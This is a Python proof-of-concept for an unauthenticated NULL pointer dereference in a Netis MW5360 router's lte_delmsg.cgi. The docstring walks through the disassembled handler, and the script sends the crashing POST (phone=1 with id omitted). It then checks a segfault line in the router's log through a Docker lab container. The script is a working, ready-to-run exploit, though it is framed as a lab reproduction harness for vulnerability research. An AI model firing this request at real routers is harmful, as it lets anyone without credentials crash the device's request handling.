#!/usr/bin/env python3
"""VULN-mw5360-90-nullderef-ltedelmsg - Netis MW5360 V1.0.1.7563 lte_delmsg.cgi
missing-id NULL pointer dereference (CWE-476).

`/cgi-bin/lte_delmsg.cgi` is dispatched to handler `lte_delmsg` (0x41d82c) with flags == 2 in
IGD_CGI_FUN_MAP (index 12), i.e. reachable before any login check.

Static data flow (netis.cgi.mips, MIPS32-LE):

    0041d860..0041d8bc  get_form_value(params, X) for X in
                          "id"        (0x428e80) -> $fp+0x20
                          "uid"       (0x428e84) -> $fp+0x24
                          "total_uid" (0x428e88) -> $fp+0x28
                          "phone"     (0x428e94) -> $fp+0x34
    0041d8c0..0041d908  if all four are NULL: printf("[\"%d\"]", 2) -> ["2"]; return
    0041d910..0041d924  memset($fp+0x38, 0, 0x80)
    0041d928            lw   $a0, 0x20($fp)      ; id -- still NULL when only uid/total_uid/phone given
    0041d92c            jal  0x42a450 (atoi)     ; atoi(NULL) -> SIGSEGV

get_form_value (0x407728) returns NULL when the named field is absent from the request.  The
handler only checks that *at least one* of the four fields is present, then calls atoi() on the
"id" pointer without a NULL check.  Sending any of uid / total_uid / phone while omitting id
reaches atoi(NULL).  The binary's SIGSEGV handler (segv_handler, 0x4071d0) writes one line to
/var/log/boa.log:

    ./lte_delmsg.cgi(segv_handler+0x40)[0x4071d0]

and the CGI child dies mid-request (HTTP 200, empty body); boa itself stays up.

Checks (all must hold for PASS):
  1. baseline: /var/log/boa.log carries no segv_handler line;
  2. unauthenticated context: skk_get.cgi?app=routerState reports login_flag=0 (no Cookie sent);
  3. control: POST lte_delmsg.cgi with only an unknown field (foo=1) -> HTTP 200 ["2"],
     no new segv line (all four recognised fields absent -> the explicit all-NULL guard fires);
  4. control: POST lte_delmsg.cgi id=1 (the "id" field present) -> the handler moves past the
     atoi() site and blocks later in lte_putAtCmdQueue (AT queue owner NetisDaemon is not part
     of the lab image); no new segv line (checked after the client timeout);
  5. trigger: POST lte_delmsg.cgi phone=1 (phone present, id absent) -> HTTP 200 empty body and
     boa.log gains exactly one `./lte_delmsg.cgi(segv_handler+0x40)[0x4071d0]` line;
  6. after: /login.html still answers 200 (boa alive; only the CGI child died).

The boa.log observation is done through `docker exec` in the lab container (the image only
publishes 80/tcp); that helper is lab-specific and documented in the report.

Usage:
    python3 poc/vuln-mw5360-90-nullderef-ltedelmsg.py --target http://127.0.0.1:56650
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-90-nullderef-ltedelmsg.py --target 127.0.0.1 --port 56650
"""
import argparse
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.request

STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
TARGET_CGI = "/cgi-bin/lte_delmsg.cgi"
SEGV_MARK = "segv_handler"
SEGV_LINE = "./lte_delmsg.cgi(segv_handler+0x40)[0x4071d0]"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, "<request failed: %s>" % e


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, "docker ps failed: %s" % e
    for line in r.stdout.splitlines():
        if ":%d->" % port in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, text=True, errors="replace", timeout=15)
        return r.returncode, (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def segv_lines(container):
    rc, out = dexe(container, "cat /var/log/boa.log 2>/dev/null")
    return [l.strip() for l in out.splitlines() if SEGV_MARK in l]


def kill_blocked_children(container):
    """Lab housekeeping: kill CGI children left blocked in the AT queue (control 4)."""
    dexe(container,
         "for p in $(/hostbin/busybox ps 2>/dev/null | /hostbin/busybox grep lte_delmsg.cgi "
         "| /hostbin/busybox grep -v grep | /hostbin/busybox awk '{print $1}'); do "
         "/hostbin/busybox kill -9 $p 2>/dev/null; done; true")


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = "http://%s:%d" % (host, port)
    print("target=%s nonce=%s" % (base, nonce() or "-"))

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print("[FAIL] find container for port %d: %s" % (port, why))
            finish("UNVERIFIED", "cannot locate lab container publishing port %d: %s" % (port, why))
    print("container=%s" % container)

    checks = Checks()
    form_hdr = {"Content-Type": "application/x-www-form-urlencoded"}

    # --- 1. baseline: no segv_handler line in boa.log -------------------------
    before = segv_lines(container)
    checks.add("baseline: boa.log has no segv_handler line", len(before) == 0,
               "segv_lines=%d" % len(before))

    # --- 2. unauthenticated context ------------------------------------------
    st, body = http_request(base + STATE_QUERY)
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated context: skk_get routerState login_flag=0 (no cookie)",
               st == 200 and lf == "0", "HTTP %d login_flag=%s" % (st, lf))

    # --- 3. control: only an unknown field -> all-NULL guard -> ["2"] ---------
    st_c1, body_c1 = http_request(base + TARGET_CGI, method="POST", data=b"foo=1",
                                  headers=form_hdr)
    after_c1 = segv_lines(container)
    checks.add('control: POST lte_delmsg.cgi foo=1 (no recognised field) -> ["2"], no segv',
               st_c1 == 200 and body_c1.strip() == '["2"]' and len(after_c1) == len(before),
               "HTTP %d body=%r segv_lines=%d" % (st_c1, body_c1.strip()[:40], len(after_c1)))

    # --- 4. control: id present -> no segv (blocks later in AT queue) ---------
    st_c2, body_c2 = http_request(base + TARGET_CGI, method="POST", data=b"id=1",
                                  headers=form_hdr, timeout=3)
    after_c2 = segv_lines(container)
    kill_blocked_children(container)
    checks.add("control: POST lte_delmsg.cgi id=1 (id present) -> no segv within 3s "
               "(handler blocks later in lte_putAtCmdQueue)",
               st_c2 == 0 and len(after_c2) == len(after_c1),
               "client=%r body=%r segv_lines=%d" % (st_c2, body_c2[:40], len(after_c2)))

    # --- 5. trigger: phone=1 with id absent -> atoi(NULL) -> SIGSEGV ----------
    st_t, body_t = http_request(base + TARGET_CGI, method="POST", data=b"phone=1",
                                headers=form_hdr)
    after = segv_lines(container)
    new = after[len(after_c2):]
    hits = [l for l in new if l == SEGV_LINE]
    print("trigger POST %s phone=1 -> HTTP %s body=%r new_segv=%r" %
          (TARGET_CGI, st_t, body_t[:40], new))
    checks.add("trigger: POST lte_delmsg.cgi phone=1 (id absent) returns HTTP 200 empty body",
               st_t == 200 and body_t.strip() == "", "HTTP %s body=%r" % (st_t, body_t[:40]))
    checks.add("trigger: boa.log gains one %s line" % SEGV_LINE,
               len(hits) == 1 and len(after) == len(after_c2) + 1,
               "segv_lines %d->%d new=%r" % (len(after_c2), len(after), new))

    # --- 6. boa itself stays alive -------------------------------------------
    st_a, _ = http_request(base + "/login.html")
    checks.add("after: /login.html still answers 200 (boa alive)", st_a == 200, "HTTP %d" % st_a)

    if args.json:
        import json
        print(json.dumps({"checks": checks.items, "container": container}, ensure_ascii=False, indent=2))

    ev = ("unauthenticated POST /cgi-bin/lte_delmsg.cgi with phone=1 and no id -> HTTP %s empty "
          "body and boa.log gained %r (segv lines %d->%d); controls: foo=1 -> %s (no segv), "
          "id=1 -> no segv (blocks in lte_putAtCmdQueue); login_flag=%s; boa alive after "
          "(login.html HTTP %d)"
          % (st_t, hits[0] if hits else None, len(after_c2), len(after),
             body_c1.strip()[:16], lf, st_a))
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
